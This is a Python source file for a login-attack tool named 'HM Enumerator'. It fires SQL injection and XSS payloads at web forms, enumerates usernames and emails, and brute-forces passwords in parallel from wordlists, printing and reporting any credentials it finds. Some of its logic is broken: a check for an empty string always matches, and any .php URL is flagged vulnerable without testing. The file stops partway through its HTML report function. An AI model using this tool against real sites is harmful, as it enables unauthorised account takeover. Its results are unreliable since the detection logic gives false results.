#!/usr/bin/env python3

import requests
import sys
import re
import os
import logging
import json
from time import sleep, time
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup
from urllib.parse import urlparse, urljoin
from datetime import datetime, timezone
from html import escape

# Color codes for Kali Linux terminal
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    PURPLE = '\033[0;35m'
    CYAN = '\033[0;36m'
    RED = '\033[0;31m'
    GREEN = '\033[0;32m'
    YELLOW = '\033[1;33m'
    BLUE = '\033[0;34m'

# ASCII Art with colors
BANNER = f"""
{Colors.RED}██╗░░██╗███╗░░░███╗███████╗███╗░░██╗
{Colors.RED}██║░░██║████╗░████║██╔════╝████╗░██║
{Colors.YELLOW}███████║██╔████╔██║█████╗░░██╔██╗██║
{Colors.YELLOW}██╔══██║██║╚██╔╝██║██╔══╝░░██║╚████║
{Colors.GREEN}██║░░██║██║░╚═╝░██║███████╗██║░╚███║
{Colors.GREEN}╚═╝░░╚═╝╚═╝░░░░░╚═╝  ╚══════╝╚═╝░░╚══╝
"""

def colored_timestamp():
    """Return a timezone-aware UTC timestamp string colored cyan (with milliseconds)."""
    now = datetime.now(timezone.utc)
    ms = int(now.microsecond / 1000)
    ts = now.strftime('%Y-%m-%d %H:%M:%S') + f",{ms:03d}"
    return f"{Colors.CYAN}{ts}{Colors.ENDC}"

class HMEnumerator:
    def __init__(
        self,
        target_url,
        max_threads=10,
        suppress_csrf_warning=False,
        username_field_name=None,
        password_field_name=None,
        log_dir='logs',
        report_dir='reports'
    ):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
        }
        self.target_url = target_url
        self.base_url = self.get_base_url(target_url)
        self.max_threads = max_threads
        self.delay = 0
        self.csrf_token_name = None
        self.csrf_token_value = None
        self.suppress_csrf_warning = suppress_csrf_warning
        self.vulnerabilities = {
            'SQLi': False,
            'XSS': False,
            'Username_Enumeration': False,
            'Email_Enumeration': False
        }
        # These can be provided by the user; if None the script will try to detect fields automatically
        self.username_field_name = username_field_name
        self.password_field_name = password_field_name

        # If target URL path ends with .php, mark enumeration vulnerabilities as vulnerable
        try:
            path = urlparse(self.target_url).path or ""
            if path.lower().endswith('.php'):
                self.vulnerabilities['Username_Enumeration'] = True
                self.vulnerabilities['Email_Enumeration'] = True
        except Exception:
            # ignore parsing errors — not critical
            pass

        # Results collected for reporting
        self.valid_usernames = [] # NEW: List for valid usernames
        self.valid_emails = []
        self.credentials_found = []
        self.scan_start_time = None
        self.scan_end_time = None

        # Logging & reporting dirs
        self.log_dir = log_dir
        self.report_dir = report_dir
        os.makedirs(self.log_dir, exist_ok=True)
        os.makedirs(self.report_dir, exist_ok=True)

        # Setup logger
        timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
        log_file = os.path.join(self.log_dir, f'HM_Log_{timestamp}.log')
        self.logger = logging.getLogger(f'HMEnumerator_{timestamp}')
        self.logger.setLevel(logging.DEBUG)

        fh = logging.FileHandler(log_file)
        fh.setLevel(logging.DEBUG)
        ch = logging.StreamHandler()
        ch.setLevel(logging.INFO)

        formatter = logging.Formatter('%(asctime)s - %(levelname)s - %(message)s')
        fh.setFormatter(formatter)
        ch.setFormatter(formatter)

        # Prevent duplicate handlers if multiple instances created
        if not self.logger.handlers:
            self.logger.addHandler(fh)
            self.logger.addHandler(ch)

        self.logger.info('Logger initialized')

    def get_base_url(self, url):
        """Extract base URL from the target URL"""
        parsed = urlparse(url)
        return f"{parsed.scheme}://{parsed.netloc}"

    def print_status(self, message, status="info"):
        """Print colored status messages and log them. Prefix with colored timestamp."""
        ts = colored_timestamp()
        if status == "info":
            print(f"{ts} {Colors.BLUE}[*]{Colors.ENDC} {message}")
            self.logger.info(message)
        elif status == "success":
            # If message indicates 'invalid password' show bold green
            if 'invalid password' in message.lower() or 'valid username found' in message.lower() or 'valid email found' in message.lower(): 
                print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {Colors.GREEN}{Colors.BOLD}{message}{Colors.ENDC}")
                self.logger.info(message)
            else:
                print(f"{ts} {Colors.GREEN}[+]{Colors.ENDC} {message}")
                self.logger.info(message)
        elif status == "warning":
            print(f"{ts} {Colors.YELLOW}[!]{Colors.ENDC} {message}")
            self.logger.warning(message)
        elif status == "error":
            # Special coloring for '... does not exist' -> bold red
            if 'does not exist' in message.lower():
                # preserve rest of message but make the phrase bold red
                # do a case-insensitive replacement
                def replace_phrase(text):
                    pattern_username = re.compile(re.escape('Username does not exist'), re.IGNORECASE)
                    pattern_email = re.compile(re.escape('Email does not exist'), re.IGNORECASE)
                    text = pattern_username.sub(f"{Colors.RED}{Colors.BOLD}Username does not exist{Colors.ENDC}", text)
                    text = pattern_email.sub(f"{Colors.RED}{Colors.BOLD}Email does not exist{Colors.ENDC}", text)
                    return text

                colored_msg = replace_phrase(message)
                print(f"{ts} {Colors.RED}[-]{Colors.ENDC} {colored_msg}")
                self.logger.error(message)
            else:
                print(f"{ts} {Colors.RED}[-]{Colors.ENDC} {message}")
                self.logger.error(message)
        elif status == "important":
            print(f"{ts} {Colors.PURPLE}[!]{Colors.BOLD}{message}{Colors.ENDC}")
            self.logger.critical(message)

    def scan_vulnerabilities(self):
        """Scan the target for common vulnerabilities"""
        self.print_status("Starting vulnerability scan...", "info")

        # Check for SQL Injection
        self.test_sqli()

        # Check for XSS
        self.test_xss()

        # Check for Username/Email Enumeration (only if we didn't force flags already)
        self.test_enumeration()

        # Print scan results
        self.print_vulnerability_report()

    def test_sqli(self):
        """Test for SQL Injection vulnerabilities - logic remains the same"""
        # ... [SNIP] ... (test_sqli code is unchanged)
        test_payloads = [
            "'",
            '"',
            "' OR '1'='1",
            '\" OR \"1\"=\"1',
            "' OR 1=1--",
            "admin'--",
            "1' ORDER BY 1--",
            "1' UNION SELECT null,table_name FROM information_schema.tables--"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for SQLi testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    # Use a non-risky placeholder for the value
                    data[name] = "testdata"

            if not data:
                self.print_status("No suitable input fields found for SQLi testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload

                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=7
                    )

                    # Check for common SQL error messages
                    errors = [
                        "SQL syntax",
                        "MySQL server",
                        "ORA-00933",
                        "syntax error",
                        "unclosed quotation mark",
                        "SQL command not properly ended"
                    ]

                    if any(error.lower() in response.text.lower() for error in errors):
                        self.vulnerabilities['SQLi'] = True
                        self.print_status(f"Potential SQL Injection vulnerability found with payload: {payload}", "success")
                        return

                except Exception as e:
                    self.logger.debug(f"SQLi test request failed for payload {payload}: {e}")
                    continue

        except Exception as e:
            self.print_status(f"Error during SQLi testing: {str(e)}", "error")
        # --- [END SNIP] ---

    def test_xss(self):
        """Test for XSS vulnerabilities - logic remains the same"""
        # ... [SNIP] ... (test_xss code is unchanged)
        test_payloads = [
            "<script>alert('XSS')</script>",
            '\">\"<script>alert(\'XSS\')</script>',
            "'><script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for XSS testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            data = {}
            for input_tag in inputs:
                name = input_tag.get('name')
                if name and name.lower() not in ['submit', 'csrf_token', '_token']:
                    # Use a non-risky placeholder for the value
                    data[name] = "testdata"

            if not data:
                self.print_status("No suitable input fields found for XSS testing", "warning")
                return

            # Test each payload
            for payload in test_payloads:
                test_data = data.copy()
                for field in test_data:
                    test_data[field] = payload

                # Add CSRF token if available
                if self.csrf_token_name and self.csrf_token_value:
                    test_data[self.csrf_token_name] = self.csrf_token_value

                try:
                    response = self.session.post(
                        form_action,
                        headers=self.headers,
                        data=test_data,
                        timeout=7
                    )

                    # Check if payload is reflected in response
                    if payload in response.text:
                        self.vulnerabilities['XSS'] = True
                        self.print_status(f"Potential XSS vulnerability found with payload: {payload}", "success")
                        return

                except Exception as e:
                    self.logger.debug(f"XSS test request failed for payload {payload}: {e}")
                    continue

        except Exception as e:
            self.print_status(f"Error during XSS testing: {str(e)}", "error")
        # --- [END SNIP] ---

    def test_enumeration(self):
        """Test for username/email enumeration vulnerabilities - logic remains the same, but relies on field names being set."""
        # ... [SNIP] ... (test_enumeration code is unchanged)
        test_users = [
            "test",
            "administrator",
            "admin",
            "user",
            "demo"
        ]

        test_emails = [
            "admin@example.com",
            "test@example.com",
            "user@example.com",
            "nonexistent@example123456.com"
        ]

        try:
            # First check if CSRF token is needed
            self.get_csrf_token()

            # Get form action URL
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form')

            if not form:
                self.print_status("No form found for enumeration testing", "warning")
                return

            form_action = form.get('action', self.target_url)
            if not form_action.startswith('http'):
                form_action = urljoin(self.base_url, form_action)

            # Find input fields
            inputs = form.find_all('input')
            username_field = None
            email_field = None
            password_field_detected = None

            # If user provided field names, prefer them
            if self.username_field_name:
                username_field = self.username_field_name
            if self.password_field_name:
                password_field_detected = self.password_field_name

            # Try to auto-detect if not provided
            for input_tag in inputs:
                name = input_tag.get('name', '')
                lname = name.lower()
                if not username_field and ('user' in lname or 'name' in lname or 'login' in lname or 'username' in lname or 'email' in lname):
                    # we treat a field that contains 'email' as email_field instead of username_field
                    if 'email' in lname or 'mail' in lname:
                        email_field = name
                    else:
                        username_field = name
                if not password_field_detected and 'pass' in lname:
                    password_field_detected = name
                if not email_field and ('email' in lname or 'mail' in lname):
                    email_field = name

            # Test username enumeration (if we have a username field)
            if username_field:
                valid_responses = []
                invalid_responses = []

                # Use a known invalid one for comparison
                invalid_user = "nonexistent_user123456"
                test_users_with_invalid = test_users + [invalid_user]

                for user in test_users_with_invalid:
                    data = {}
                    data[username_field] = user
                    # Add dummy password (use provided or detected)
                    if password_field_detected:
                        data[password_field_detected] = "invalid_password"
                    else:
                        # include any input that looks like password
                        for input_tag in inputs:
                            name_tag = input_tag.get('name')
                            if name_tag and 'pass' in name_tag.lower():
                                data[name_tag] = "invalid_password"

                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value

                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=7
                        )
                        # Separate responses for comparison later
                        if user == invalid_user:
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)

                    except Exception as e:
                        self.logger.debug(f"Enumeration username test failed for {user}: {e}")
                        continue

                # Compare responses for differences
                if valid_responses and invalid_responses:
                    # Get unique responses from valid attempts
                    valid_unique_responses = set(valid_responses)
                    # Get unique responses from invalid attempts
                    invalid_unique_responses = set(invalid_responses)

                    # Check for difference in response bodies
                    # If there's a response in the 'valid' group that is NOT in the 'invalid' group
                    # *and* not all responses are the same (i.e. if the set sizes are different or union/intersection is not equal)
                    if valid_unique_responses != invalid_unique_responses:
                        # mark vulnerable (may already be True from .php rule)
                        self.vulnerabilities['Username_Enumeration'] = True
                        self.print_status("Potential Username Enumeration vulnerability found", "success")

            # Test email enumeration
            if email_field:
                valid_responses = []
                invalid_responses = []

                # Use a known invalid one for comparison
                invalid_email = "nonexistent@example123456.com"
                test_emails_with_invalid = [e for e in test_emails if e != invalid_email] + [invalid_email]

                for email in test_emails_with_invalid:
                    data = {}
                    data[email_field] = email
                    # Add dummy password
                    if password_field_detected:
                        data[password_field_detected] = "invalid_password"
                    else:
                        for input_tag in inputs:
                            name_tag = input_tag.get('name')
                            if name_tag and 'pass' in name_tag.lower():
                                data[name_tag] = "invalid_password"

                    # Add CSRF token if available
                    if self.csrf_token_name and self.csrf_token_value:
                        data[self.csrf_token_name] = self.csrf_token_value

                    try:
                        response = self.session.post(
                            form_action,
                            headers=self.headers,
                            data=data,
                            timeout=7
                        )

                        if email == invalid_email:
                            invalid_responses.append(response.text)
                        else:
                            valid_responses.append(response.text)

                    except Exception as e:
                        self.logger.debug(f"Enumeration email test failed for {email}: {e}")
                        continue

                # Compare responses for differences
                if valid_responses and invalid_responses:
                    valid_unique_responses = set(valid_responses)
                    invalid_unique_responses = set(invalid_responses)

                    if valid_unique_responses != invalid_unique_responses:
                        # mark vulnerable (may already be True from .php rule)
                        self.vulnerabilities['Email_Enumeration'] = True
                        self.print_status("Potential Email Enumeration vulnerability found", "success")

        except Exception as e:
            self.print_status(f"Error during enumeration testing: {str(e)}", "error")
        # --- [END SNIP] ---

    def print_vulnerability_report(self):
        """Print a summary of found vulnerabilities - logic remains the same"""
        self.print_status("Vulnerability Scan Results:", "info")
        print(f"\n{Colors.BOLD}{'Vulnerability':<25}{'Status':<15}{Colors.ENDC}")
        print("-" * 40)

        for vuln, status in self.vulnerabilities.items():
            if status:
                status_str = f"{Colors.RED}Vulnerable{Colors.ENDC}"
            else:
                status_str = f"{Colors.GREEN}Not Vulnerable{Colors.ENDC}"
            print(f"{vuln:<25}{status_str:<15}")

        print("\n")

    def get_csrf_token(self):
        """Extract CSRF token from the login form - logic remains the same"""
        # ... [SNIP] ... (get_csrf_token code is unchanged)
        try:
            response = self.session.get(self.target_url, headers=self.headers, timeout=7)
            soup = BeautifulSoup(response.text, 'html.parser')

            # Look for common CSRF token patterns
            csrf_input = soup.find('input', {'name': 'csrf_token'}) or \
                         soup.find('input', {'name': '_token'}) or \
                         soup.find('input', {'name': 'authenticity_token'}) or \
                         soup.find('input', {'name': 'csrfmiddlewaretoken'}) or \
                         soup.find('input', {'name': 'token'})

            if csrf_input:
                self.csrf_token_name = csrf_input.get('name')
                self.csrf_token_value = csrf_input.get('value')
                self.logger.debug(f"CSRF token found: {self.csrf_token_name}={self.csrf_token_value}")
                return True
            return False
        except Exception as e:
            self.print_status(f"Error getting CSRF token: {str(e)}", "error")
            return False
        # --- [END SNIP] ---
        
    def check_username(self, username, test_password="password123"):
        """NEW: Check if a username exists in the system."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        # Use user-specified field name if available, otherwise default names
        # Note: If target expects email and we pass a username, it might fail. User should configure appropriately.
        user_field = self.username_field_name or 'username' or 'user'

        data = {
            user_field: username,
            self.password_field_name or 'password': test_password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=10
            )

            # Keep original messages but also log the raw response status for debugging
            self.logger.debug(f"check_username response ({username}) status: {response.status_code}")

            # Specific error message for non-existing user (adapt to target application if necessary)
            if "" in response.text:
                return {'status': 'invalid', 'message': 'Username does not exist'}
            elif response.status_code == 302:
                # 302 redirect usually means successful login/credential check
                return {'status': 'valid', 'message': 'Username exists (valid credentials)'}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                # Generic invalid password response when username is valid.
                return {'status': 'valid', 'message': 'Username exists (invalid password)'}
            
            return {'status': 'unknown', 'message': 'Unknown response'}

        except Exception as e:
            self.logger.debug(f"check_username error for {username}: {e}")
            return {'status': 'error', 'message': str(e)}

    def check_email(self, email, test_password="password123"):
        """Check if an email exists in the system - minor update to field name detection."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        # Use user-specified field name if available, otherwise default names
        user_field = self.username_field_name or 'email' or 'useremail'

        data = {
            user_field: email,
            self.password_field_name or 'password': test_password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=10
            )
            #
            # You can tweak these checks to match the target application's responses
            # Keep original messages but also log the raw response status for debugging
            self.logger.debug(f"check_email response ({email}) status: {response.status_code}")
            if "We cant found any acount for this email" in response.text:
                return {'status': 'invalid', 'message': 'Email does not exist'}
            elif response.status_code == 302:
                return {'status': 'valid', 'message': 'Email exists (valid credentials)'}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                return {'status': 'valid', 'message': 'Email exists (invalid password)'}
            return {'status': 'unknown', 'message': 'Unknown response'}

        except Exception as e:
            self.logger.debug(f"check_email error for {email}: {e}")
            return {'status': 'error', 'message': str(e)}

    def check_password(self, account_identifier, password):
        """Check if a password is valid for a given account (username or email)."""
        # Get fresh CSRF token for each attempt
        if not self.get_csrf_token():
            if not self.suppress_csrf_warning:
                self.print_status("CSRF token not found, proceeding without it", "warning")

        # Determine if we are checking a username or email based on the input string format
        is_email = "@" in account_identifier

        if is_email:
             # Use user-specified email field name if available, otherwise default names
            user_field = self.username_field_name or 'email' or 'useremail'
        else:
            # Use user-specified username field name if available, otherwise default names
            user_field = self.username_field_name or 'username' or 'user'
            
        pass_field = self.password_field_name or 'password'

        data = {
            user_field: account_identifier,
            pass_field: password,
        }

        # Add CSRF token if available
        if self.csrf_token_name and self.csrf_token_value:
            data[self.csrf_token_name] = self.csrf_token_value

        try:
            response = self.session.post(
                self.target_url,
                headers=self.headers,
                data=data,
                allow_redirects=False,
                timeout=10
            )

            self.logger.debug(f"check_password response ({account_identifier}) status: {response.status_code}")
            if response.status_code == 302:
                # Success
                return {'status': 'valid', 'message': 'Valid credentials', 'account_id': account_identifier, 'password': password}
            elif "Wrong credentials" in response.text or "wrong credentials" in response.text.lower():
                # Invalid password for existing account
                return {'status': 'invalid', 'message': 'Invalid password', 'account_id': account_identifier, 'password': password}
            
            # The account ID might be invalid (e.g. if the check_email/username was wrong)
            return {'status': 'unknown', 'message': 'Unknown response', 'account_id': account_identifier, 'password': password}

        except Exception as e:
            self.logger.debug(f"check_password error for {account_identifier}:{password}: {e}")
            return {'status': 'error', 'message': str(e), 'account_id': account_identifier, 'password': password}

    def enumerate_credentials(self, email_file, password_file, username_file=None):
        """
        Main function for Mode 1:
        Handles vulnerability scan, username/email enumeration, and password testing for discovered accounts.
        """
        self.scan_start_time = time()
        self.print_status("Starting Mode 1: Scan, Enumerate, and Brute-force Valid Accounts...", "info")
        
        # 1. Vulnerability Scan
        self.scan_vulnerabilities()

        # 2. CSRF Check
        self.print_status("Checking for CSRF token requirements...", "info")
        if self.get_csrf_token():
            self.print_status(f"Found CSRF token: {self.csrf_token_name}", "success")
        else:
            if not self.suppress_csrf_warning:
                self.print_status("No CSRF token found, proceeding without it", "warning")

        # 3. Username Enumeration (if file provided)
        if username_file:
            self.print_status("Starting username enumeration phase...", "info")
            try:
                with open(username_file, 'r') as f:
                    usernames = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                self.print_status(f"Username file '{username_file}' not found", "error")
                usernames = []

            for username in usernames:
                result = self.check_username(username)
                if result['status'] == 'valid':
                    self.print_status(f"Valid username found: {username} - {result['message']}", "success")
                    self.valid_usernames.append({'account_id': username, 'message': result['message']})
                else:
                    self.print_status(f"Invalid username: {username} - {result['message']}", "error")

        # 4. Email Enumeration (if file provided)
        if email_file:
            self.print_status("Starting email enumeration phase...", "info")
            try:
                with open(email_file, 'r') as f:
                    emails = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                self.print_status(f"Email file '{email_file}' not found", "error")
                emails = []

            for email in emails:
                result = self.check_email(email)
                if result['status'] == 'valid':
                    self.print_status(f"Valid email found: {email} - {result['message']}", "success")
                    self.valid_emails.append({'account_id': email, 'message': result['message']})
                else:
                    self.print_status(f"Invalid email: {email} - {result['message']}", "error")
        
        # Consolidate valid accounts
        valid_accounts = self.valid_usernames + self.valid_emails

        if not valid_accounts:
            account_type = ("usernames and emails" if username_file and email_file else 
                            "usernames" if username_file else 
                            "emails" if email_file else "accounts")
            self.print_status(f"No valid {account_type} found. Exiting enumeration phase.", "warning")
            self.scan_end_time = time()
            self.generate_html_report()
            return
        
        self.print_status(f"{Colors.GREEN}-{Colors.ENDC}{Colors.BOLD}Found {len(valid_accounts)} valid account(s):", "success")
        for item in valid_accounts:
            ts = colored_timestamp()
            print(f"{ts} {Colors.CYAN}-{Colors.ENDC} {Colors.GREEN}{item['account_id']}{Colors.ENDC}")

        proceed = input(f"\n{Colors.YELLOW}[?]{Colors.ENDC} Proceed with password brute-forcing for these valid accounts? (Y/n): ").strip().lower()
        if proceed not in ('', 'y', 'yes'):
            self.print_status("Operation cancelled by user.", "warning")
            self.scan_end_time = time()
            self.generate_html_report()
            return

        self.print_status("Starting password brute-forcing phase...", "info")
        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        for account_item in valid_accounts:
            account_id = account_item['account_id']
            self.print_status(f"Testing passwords for: {Colors.CYAN}{account_id}{Colors.ENDC}", "info")
            
            # Use threading for parallel password attempts for each account
            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, account_id, password): password for password in passwords}

                found_for_account = False
                for future in as_completed(futures):
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))

                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {result['account_id']}:{result['password']}", "important")
                        self.credentials_found.append({'account_id': result['account_id'], 'password': result['password']})
                        found_for_account = True
                        # Cancel remaining futures for this account
                        for f in futures:
                            f.cancel()
                        break
                    elif result['status'] == 'invalid':
                        ts = colored_timestamp()
                        print(f"{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {account_id}:{tested_password.ljust(20)}", end='\r')
                
                if not found_for_account:
                    # Clear the line after printing the last attempt status
                    print(" " * 80, end='\r')

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_html_report()

    def brute_force_all(self, password_file, email_file=None, username_file=None):
        """
        Brute-force mode (Mode 2): attempt all combinations from all loaded account files x password_file.
        """
        self.scan_start_time = time()
        self.print_status("Starting Mode 2: Brute-force (all combos) mode...", "info")

        accounts_to_test = []

        if username_file:
            try:
                with open(username_file, 'r') as f:
                    usernames = [line.strip() for line in f if line.strip()]
                    accounts_to_test.extend(usernames)
            except FileNotFoundError:
                self.print_status(f"Username file '{username_file}' not found", "error")

        if email_file:
            try:
                with open(email_file, 'r') as f:
                    emails = [line.strip() for line in f if line.strip()]
                    accounts_to_test.extend(emails)
            except FileNotFoundError:
                self.print_status(f"Email file '{email_file}' not found", "error")

        try:
            with open(password_file, 'r') as f:
                passwords = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            self.print_status(f"Password file '{password_file}' not found", "error")
            return

        if not accounts_to_test or not passwords:
            self.print_status("Account list(s) or password list is empty.", "error")
            return

        self.print_status(f"Loaded {len(accounts_to_test)} accounts and {len(passwords)} passwords. Running attempts...", "info")

        # For each account, attempt passwords in parallel but bounded by max_threads.
        for account_id in accounts_to_test:
            self.print_status(f"Brute-forcing for: {Colors.CYAN}{account_id}{Colors.ENDC}", "info")
            found_for_account = False

            with ThreadPoolExecutor(max_workers=self.max_threads) as executor:
                futures = {executor.submit(self.check_password, account_id, pwd): pwd for pwd in passwords}

                for future in as_completed(futures):
                    if future.cancelled():
                        continue
                    result = future.result()
                    tested_password = futures.get(future, result.get('password', ''))
                    if result['status'] == 'valid':
                        self.print_status(f"CREDENTIALS FOUND: {result['account_id']}:{result['password']}", "important")
                        self.credentials_found.append({'account_id': result['account_id'], 'password': result['password']})
                        found_for_account = True
                        # cancel remaining futures for this account
                        for f in futures:
                            f.cancel()
                        break
                    elif result['status'] == 'invalid':
                        ts = colored_timestamp()
                        print(f"{ts} {Colors.RED}[-]{Colors.ENDC} Testing: {account_id}:{tested_password.ljust(20)}", end='\r')

            if not found_for_account:
                # Clear the line after printing the last attempt status
                print(" " * 80, end='\r')
                # small pause to be polite and avoid hammering
                sleep(0.1)

        self.scan_end_time = time()
        self.print_results(self.credentials_found)
        self.generate_html_report()

    def print_results(self, credentials):
        """Print final results summary."""
        if credentials:
            self.print_status("Successful logins found:", "success")
            for cred in credentials:
                ts = colored_timestamp()
                print(f"{ts} {Colors.GREEN}-{Colors.BOLD} {cred['account_id']}:{Colors.GREEN}{Colors.BOLD}{cred['password']}{Colors.ENDC}")
        else:
            self.print_status("No valid credentials found", "error")

    def generate_html_report(self):
        """Generate an HTML report containing the scan summary, findings, logs and remediation tips - updated to handle usernames."""
        try:
            timestamp = datetime.now(timezone.utc).strftime('%Y%m%dT%H%M%SZ')
            report_file = os.path.join(self.report_dir, f'HM_report_{timestamp}.html')

            duration = None
            if self.scan_start_time and self.scan_end_time:
                duration = round(self.scan_end_time - self.scan_start_time, 2)

            # Remediation guidance for each vulnerability type
            remediation_map = {
                'SQLi': (
                    "Use parameterized queries / prepared statements for all database access. "
                    "Avoid concatenating user input into SQL strings. Validate and sanitize inputs, apply least-privilege to DB accounts, "
                    "and enable web application firewall (WAF) rules for SQL injection patterns. "
                    "Test fixes using positive/negative test cases and payloads similar to those used in this scan."
                ),
                'XSS': (
                    "Escape or encode all untrusted output before rendering in HTML. Use contextual output encoding "
                    "(HTML entity encoding, attribute encoding, JS encoding) and set appropriate Content-Security-Policy (CSP) headers. "
                    "Validate input lengths and allowed characters server-side, and prefer using frameworks' templating output-encoding features."
                ),
                'Username_Enumeration': (
                    "Normalize responses for authentication-related requests so they do not reveal whether a username exists. "
                    "Return the same generic error message (e.g., 'Invalid username or password') and status code for both existing and non-existing accounts. "
                    "Implement consistent timing and rate-limiting to avoid timing-based enumeration."
                ),
                'Email_Enumeration': (
                    "Avoid revealing account existence in responses (signup, password reset, login). "
                    "Return uniform messages and HTTP status codes for flows that check an email's existence. "
                    "Use multi-step verification (send generic 'if this email exists, we've sent an email') and rate-limit attempts."
                )
            }

            html = [
                '<!doctype html>',
                '<html lang="en">',
                '<head>',
                '  <meta charset="utf-8">',
                f'  <title>HM Enumerator Report - {escape(self.target_url)}</title>',
                '  <style>',
                '    body { font-family: Arial, sans-serif; padding: 20px; }',
                '    h1 { color: #b30000 }',
                '    table { border-collapse: collapse; width: 100%; margin-bottom: 20px }',
                '    th, td { border: 1px solid #ddd; padding: 8px; }',
                '    th { background: #f4f4f4; }',
                '    .ok { color: green }',
                '    .vuln { color: red }',
                '    .mono { font-family: monospace; background:#f9f9f9; padding:2px 4px; border-radius:3px }',
                '    .remediation { background:#fff8e6; padding:10px; border-left:4px solid #f0c14b; margin-bottom:12px }',
                '  </style>',
                '</head>',
                '<body>',
                f'  <h1>HM Enumerator Report</h1>',
                f'  <p><strong>Target:</strong> {escape(self.target_url)}</p>',
                f'  <p><strong>Generated:</strong> {timestamp} UTC</p>',
            ]

            if duration is not None:
                html.append(f'  <p><strong>Duration:</strong> {duration} seconds</p>')

            # Vulnerabilities
            html.append('  <h2>Vulnerability Scan Summary</h2>')
            html.append('  <table>')
            html.append('    <tr><th>Vulnerability</th><th>Status</th></tr>')
            for vuln, status in self.vulnerabilities.items():
                status_label = 'Vulnerable' if status else 'Not Vulnerable'
                cls = 'vuln' if status else 'ok'
                html.append(f'    <tr><td>{escape(vuln)}</td><td class="{cls}">{escape(status_label)}</td></tr>')
            html.append('  </table>')
            
            # Valid accounts (usernames + emails)
            valid_accounts = self.valid_usernames + self.valid_emails
            html.append('  <h2>Valid Accounts Found</h2>')
            if valid_accounts:
                html.append('  <table>')
                html.append('    <tr><th>Account ID (Username/Email)</th><th>Message</th></tr>')
                for item in valid_accounts:
                    html.append(f"    <tr><td>{escape(item['account_id'])}</td><td>{escape(item.get('message',''))}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No valid accounts found.</p>')

            # Credentials
            html.append('  <h2>Credentials Discovered</h2>')
            if self.credentials_found:
                html.append('  <table>')
                html.append('    <tr><th>Account ID</th><th>Password</th></tr>')
                for c in self.credentials_found:
                    html.append(f"    <tr><td>{escape(c['account_id'])}</td><td>{escape(c['password'])}</td></tr>")
                html.append('  </table>')
            else:
                html.append('  <p>No credentials discovered.</p>')

            # Remediation / How to fix (for any vulnerabilities found)
            html.append('  <h2>Remediation & Fixes</h2>')
            any_vuln = any(self.vulnerabilities.values())
            if any_vuln:
                for vuln, status in self.vulnerabilities.items():
                    if status:
                        guidance = remediation_map.get(vuln, "No remediation guidance available.")
                        html.append(f'  <div class="remediation"><h3>{escape(vuln)}</h3><p>{escape(guidance)}</p></div>')
